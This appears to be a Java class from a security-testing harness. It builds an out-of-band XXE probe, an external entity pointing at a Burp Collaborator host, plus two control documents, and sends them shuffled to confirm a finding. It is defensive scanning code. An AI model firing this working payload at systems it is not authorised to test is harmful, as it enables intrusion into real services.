package com.harness.llm.logic;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.Random;
import java.util.regex.Pattern;

/**
 * xxe_validation's target check and payloads. ValidationExecutor sends the
 * payload with a Burp Collaborator host (active mode only) and posts the
 * payload id and the interactions Collaborator returned; the harness judges.
 *
 * An interaction is only the start: an endpoint that fetches any address it
 * finds in a text calls the payload's too. So the payload and two documents
 * with the same address and no external entity are then sent as often, in a
 * random order, each with a host of its own (closingOrder).
 */
public final class XxeCollaboratorLogic {

    private static final Pattern XML_DECLARATION = Pattern.compile("^\\s*<\\?xml\\b", Pattern.CASE_INSENSITIVE);
    private static final Pattern XML_ROOT_ELEMENT = Pattern.compile("^\\s*<[a-zA-Z_][\\w:-]*[\\s>]");

    private XxeCollaboratorLogic() {}

    /**
     * True if this exchange is worth an XXE test at all: either the
     * Content-Type says so, or the body itself is well-formed-looking
     * XML. Checking the body too (not just Content-Type) matters
     * because some real APIs accept XML with an incorrect or generic
     * Content-Type header.
     */
    public static boolean isXmlLike(String contentType, String body) {
        if (contentType != null && contentType.toLowerCase().contains("xml")) return true;
        if (body == null || body.isBlank()) return false;
        String trimmed = body.stripLeading();
        return XML_DECLARATION.matcher(trimmed).find() || XML_ROOT_ELEMENT.matcher(trimmed).find();
    }

    /**
     * Builds a minimal, schema-agnostic external-entity test document
     * rather than trying to graft an entity reference into the
     * original body's (unknown) schema. This deliberately replaces the
     * original body entirely: external entity resolution happens
     * during low-level XML parsing, generally before any
     * application-level schema validation, so a Collaborator
     * interaction is expected to fire even if the application then
     * rejects the document afterward for looking nothing like what it
     * expected. If the parser never reaches entity resolution at all
     * (e.g. it validates against a schema before parsing, which is
     * unusual but possible), this specific payload shape would produce
     * a false negative -- inconclusive, not a proof of safety.
     */
    public static String buildPayload(String collaboratorHost) {
        return "<?xml version=\"1.0\"?>\n"
                + "<!DOCTYPE harness [<!ENTITY xxe SYSTEM \"http://" + collaboratorHost + "/xxe\">]>\n"
                + "<harness>&xxe;</harness>";
    }

    /** The same document with the address as the plain text of an internal entity. */
    public static String buildPlainEntity(String collaboratorHost) {
        return buildPayload(collaboratorHost).replace("ENTITY xxe SYSTEM ", "ENTITY xxe        ");
    }

    /** The same words around the address inside a comment of the document type. */
    public static String buildComment(String collaboratorHost) {
        return "<?xml version=\"1.0\"?>\n"
                + "<!DOCTYPE harness [<!--TITY xxe SYSTEM \"http://" + collaboratorHost + "/xxe\">-->]>\n"
                + "<harness>xxe</harness>";
    }

    /** One request of the closing proof. */
    public enum Document {
        ENTITY, PLAIN_ENTITY, COMMENT;

        public boolean isControl() { return this != ENTITY; }

        public String build(String collaboratorHost) {
            return switch (this) {
                case ENTITY -> buildPayload(collaboratorHost);
                case PLAIN_ENTITY -> buildPlainEntity(collaboratorHost);
                case COMMENT -> buildComment(collaboratorHost);
            };
        }
    }

    /** How often each side is repeated: 8 for a read, 3 for a request that may write. */
    public static int repeats(String method) {
        return "GET".equalsIgnoreCase(method) || "HEAD".equalsIgnoreCase(method) ? 8 : 3;
    }

    /** `repeats` times the payload and as many controls, the two kinds in turn, shuffled together. */
    public static List<Document> closingOrder(int repeats, Random random) {
        List<Document> order = new ArrayList<>();
        for (int i = 0; i < repeats; i++) {
            order.add(Document.ENTITY);
            order.add(i % 2 == 0 ? Document.PLAIN_ENTITY : Document.COMMENT);
        }
        Collections.shuffle(order, random);
        return order;
    }
}
